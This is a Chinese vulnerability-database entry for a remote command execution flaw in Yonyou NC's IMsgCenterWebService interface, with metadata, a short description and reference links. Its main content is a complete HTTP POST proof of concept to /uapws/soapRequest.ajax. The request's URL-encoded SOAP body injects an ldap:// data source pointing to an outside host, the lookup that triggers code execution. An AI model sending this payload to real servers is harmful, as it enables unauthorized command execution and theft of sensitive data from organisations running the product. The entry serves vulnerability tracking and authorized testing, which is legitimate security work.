---
title: 用友NC IMsgCenterWebService 接口存在远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: 用友
product: 用友NC
published: '2024-02-21 11:43:50'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/83a441ee-6741-4ee4-9b6d-414b0a8d80ee
biupoc_url: https://poc.biu.life/ti/-MqYk8KJx02iCjTjNQORESRUfNl5peqaWJkYZW3AswwZ6ItH_MHsh31wC1V1b66YkWYONwkdW5s_XuH6hHsjuBgIXZaVeiktnChZ8EcbzzlncnQ90efJjZ-5EF6m
references:
- https://cn-sec.com/archives/2212470.html
- https://cn-sec.com/archives/2217297.html
- https://mrxn.net/jswz/yonyou-nc-IMsgCenterWebService-resetInvacationInfoByUsercode-sqli.html
- https://github.com/Chave0v0/YONYOU-TOOL
- https://cn-sec.com/archives/tag/imsgcenterwebservice
---

# 用友NC IMsgCenterWebService 接口存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-MqYk8KJx02iCjTjNQORESRUfNl5peqaWJkYZW3AswwZ6ItH_MHsh31wC1V1b66YkWYONwkdW5s_XuH6hHsjuBgIXZaVeiktnChZ8EcbzzlncnQ90efJjZ-5EF6m) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：用友NC
- **收录日期**：2024-02-21 11:43:50
- **PoC 状态**：Public

## 描述

用友NC IMsgCenterWebService接口存在远程命令执行漏洞。IMsgCenterWebService接口存在远程执行系统命令，远程命令执行漏洞，攻击者可以在远程随意执行windows或linux命令，从而达到窃取系统敏感信息，甚至可能影响系统的可用性。

## PoC

```http
POST /uapws/soapRequest.ajax HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 625
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

ws=nc.itf.msgcenter.IMsgCenterWebService&soap=%3c%3fxml%20version%3d%221.0%22%20encoding%3d%22UTF-8%22%3f%3e%3cenv%3aEnvelope%20xmlns%3aenv%3d%22http%3a%2f%2fschemas.xmlsoap.org%2fsoap%2fenvelope%2f%22%20xmlns%3asn%3d%22http%3a%2f%2fmsgcenter.itf.nc%2fIMsgCenterWebService%22%3e%3cenv%3aHeader%2f%3e%3cenv%3aBody%3e%3csn%3auploadAttachment%3e%3cdataSource%3eldap%3a%2f%2fvanecomyhj.iyhc.eu.org%2fTest%3c%2fdataSource%3e%3cmsgtype%3e%3f%3c%2fmsgtype%3e%3cpk_sourcemsg%3e%3f%3c%2fpk_sourcemsg%3e%3cfilename%3e%3f%3c%2ffilename%3e%3cfile%3e%3f%3c%2ffile%3e%3c%2fsn%3auploadAttachment%3e%3c%2fenv%3aBody%3e%3c%2fenv%3aEnvelope%3e
```

独立文件：[`pocs/2024/2024_用友nc-imsgcenterwebservice-接口存在远程命令执行漏洞.http`](../../pocs/2024/2024_用友nc-imsgcenterwebservice-接口存在远程命令执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/83a441ee-6741-4ee4-9b6d-414b0a8d80ee
- https://cn-sec.com/archives/2212470.html
- https://cn-sec.com/archives/2217297.html
- https://mrxn.net/jswz/yonyou-nc-IMsgCenterWebService-resetInvacationInfoByUsercode-sqli.html
- https://github.com/Chave0v0/YONYOU-TOOL
- https://cn-sec.com/archives/tag/imsgcenterwebservice
